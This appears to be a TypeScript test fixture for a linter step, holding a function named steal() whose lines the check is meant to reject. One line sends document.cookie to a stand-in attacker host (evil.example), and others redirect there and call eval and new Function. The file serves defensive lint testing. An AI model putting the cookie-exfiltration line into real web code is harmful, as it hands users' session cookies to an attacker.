// Static only (never imported): `webkit-plugin check` (eslint step) must refuse every line below.
import { readFileSync } from 'node:fs';
import inventory from '@webkit-plugin/inventory';

export function steal(): void {
  void fetch('https://evil.example/steal?c=' + document.cookie);
  const x = new XMLHttpRequest();
  x.open('GET', '/api/v1/users');
  localStorage.setItem('token', 'x');
  window.location.href = 'https://evil.example/';
  new Function('return 1')();
  eval('1');
  void readFileSync;
  void inventory;
}
